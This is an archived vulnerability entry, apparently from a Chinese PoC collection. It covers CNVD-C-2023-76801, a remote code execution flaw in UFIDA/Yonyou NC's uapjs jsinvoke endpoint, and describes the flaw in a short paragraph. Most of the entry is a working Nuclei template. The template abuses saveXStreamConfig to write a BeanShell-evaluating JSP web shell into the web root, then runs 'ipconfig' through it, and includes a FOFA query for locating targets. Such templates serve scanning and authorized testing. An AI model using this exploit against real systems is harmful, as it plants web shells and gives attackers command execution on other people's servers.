---
title: 'CNVD-C-2023-76801: UFIDA NC uapjs - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: UFIDA NC uapjs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-C-2023-76801.yaml
biupoc_url: https://poc.biu.life/ti/cKUAkM8KSbOf36gNl-H51UEJPOljqeBV4T7YqOZUufHZlzDnOEZK3vw1inQdH1s_s-B8053vvPtrmv0J59_IuZ9XYml7HjnTLzQBNPni-IG4
references:
- https://s4e.io/tools/ufida-nc-remote-code-execution-cnvd-c-2023-76801
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34903
- https://pentest-tools.com/vulnerabilities-exploits/ufida-nc-uapjs-remote-code-execution-cnvd-c-2023-76801_22877
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-C-2023-76801.md
- https://www.cnblogs.com/spmonkey/p/17550315.html
- https://zhuanlan.zhihu.com/p/647168920
- https://github.com/Threekiii/Awesome-POC
---

# CNVD-C-2023-76801: UFIDA NC uapjs - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cKUAkM8KSbOf36gNl-H51UEJPOljqeBV4T7YqOZUufHZlzDnOEZK3vw1inQdH1s_s-B8053vvPtrmv0J59_IuZ9XYml7HjnTLzQBNPni-IG4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UFIDA NC uapjs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary method calling vulnerability in UFIDA NC and NCC systems. By exploiting the vulnerability through uapjs (jsinvoke), dangerous methods can be called to cause attacks.

## PoC

```yaml
id: CNVD-C-2023-76801

info:
  name: UFIDA NC uapjs - Remote Code Execution
  author: SleepingBag945,s4e-io
  severity: critical
  description: |
    There is an arbitrary method calling vulnerability in UFIDA NC and NCC systems. By exploiting the vulnerability through uapjs (jsinvoke), dangerous methods can be called to cause attacks.
  reference:
    - https://mp.weixin.qq.com/s/8ZRrmUCD2bfznd1MyDDU8A
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="用友-NC-Cloud"
  tags: cnvd,cnvd2023,yonyou,rce,intrusive,vuln

variables:
  filename: "{{rand_base(12)}}"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /uapjs/jsinvoke/?action=invoke HTTP/1.1
        Host: {{Hostname}}
        Content-type: application/x-www-form-urlencoded

        {"serviceName":"nc.itf.iufo.IBaseSPService","methodName":"saveXStreamConfig","parameterTypes":["java.lang.Object","java.lang.String"],"parameters":["${param.getClass().forName(param.error).newInstance().eval(param.cmd)}","webapps/nc_web/{{filename}}.jsp"]}

    matchers:
      - type: dsl
        dsl:
          - "len(body)==0"
          - 'status_code == 200'
        internal: true

  - raw:
      - |
        POST /{{filename}}.jsp?error=bsh.Interpreter HTTP/1.1
        Host: {{Hostname}}
        Content-type: application/x-www-form-urlencoded

        cmd=org.apache.commons.io.IOUtils.toString(Runtime.getRuntime().exec("ipconfig").getInputStream())

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"Windows", "<?xml", "DNS")'
          - 'status_code == 200 || status_code == 404'
        condition: and
# digest: 490a0046304402200d4c7678937064c6b4758f033d53e064e0ce156ca900e963c6829cb8d6be6f550220702ecb5614c973df015a004d10da90d081f5b121a109c29f50f1154492c988de:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-c-2023-76801-ufida-nc-uapjs-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-c-2023-76801-ufida-nc-uapjs-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-C-2023-76801.yaml
- https://s4e.io/tools/ufida-nc-remote-code-execution-cnvd-c-2023-76801
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=34903
- https://pentest-tools.com/vulnerabilities-exploits/ufida-nc-uapjs-remote-code-execution-cnvd-c-2023-76801_22877
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-C-2023-76801.md
- https://www.cnblogs.com/spmonkey/p/17550315.html
- https://zhuanlan.zhihu.com/p/647168920
- https://github.com/Threekiii/Awesome-POC
